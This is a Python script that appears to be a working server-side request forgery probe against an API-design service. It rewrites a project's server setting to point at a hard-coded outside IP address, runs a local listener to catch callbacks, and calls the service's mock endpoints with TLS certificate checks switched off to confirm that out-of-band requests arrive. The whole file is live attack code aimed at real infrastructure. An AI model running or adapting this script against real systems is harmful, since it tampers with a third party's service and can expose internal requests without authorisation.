import json, ssl, urllib.request, urllib.error, time, threading, http.server, socketserver
BASE="https://api.eu.apidog.com"
TOK=open('/root/i85633/tok').read().strip(); DEV="e29ac6b9d69c"; TEAM=19780
PID=int(open('/root/i85633/pid').read())
PORT=18433
hits=[]
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append(('GET',self.path,dict(self.headers))); self.send_response(200); self.end_headers(); self.wfile.write(b"oob")
    def do_POST(self):
        n=int(self.headers.get('Content-Length','0') or 0); body=self.rfile.read(n)
        hits.append(('POST',self.path,dict(self.headers),body[:200])); self.send_response(200); self.end_headers(); self.wfile.write(b"oob")
    def log_message(self,*a): pass
srv=socketserver.ThreadingTCPServer(('0.0.0.0',PORT),H); srv.daemon_threads=True
threading.Thread(target=srv.serve_forever,daemon=True).start()
def call(method,path,body=None):
    H2={'Authorization':TOK,'X-Device-Id':DEV,'X-Client-Version':'2.8.57','X-Client-Mode':'WEB','Origin':'https://app.eu.apidog.com','Accept':'application/json','Content-Type':'application/json','User-Agent':'Mozilla/5.0','X-Team-Id':str(TEAM),'X-Project-Id':str(PID)}
    data=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=H2)
    try:
        x=urllib.request.urlopen(r,timeout=30); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)
def gethit(path):
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    try:
        x=urllib.request.urlopen("https://mock.eu.apidog.com"+path,timeout=15,context=ctx); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)
s,b=call('GET','/api/v1/projects/%d/settings'%PID); st=json.loads(b)['data']
print('servers before=',json.dumps(st.get('servers'))[:300])
st['servers']=[{'id':'default','name':'default','url':'http://204.44.67.184:%d'%PORT}]
s,b=call('PUT','/api/v1/projects/%d/settings'%PID,st)
print('PUT servers',s,b[:120].replace('\n',' '))
s,b=call('GET','/api/v1/projects/%d/settings'%PID); st2=json.loads(b)['data']; print('servers after=',json.dumps(st2.get('servers'))[:300])
for p in ['/m1/%d-0-default/ssrfprobe123'%PID,'/m1/%d-0-default/probe'%PID,'/m1/%d-0-default/deep/ssrf/x'%PID]:
    print('hit',p,'=>',gethit(p))
time.sleep(4)
print('OOB_HITS=%d'%len(hits))
for h in hits[:5]:
    print(' OOB',h[0],h[1],{k:v for k,v in h[2].items() if k.lower() in ('host','user-agent','x-forwarded-for','content-type')})
if not hits: print('NO OOB CALLBACK')
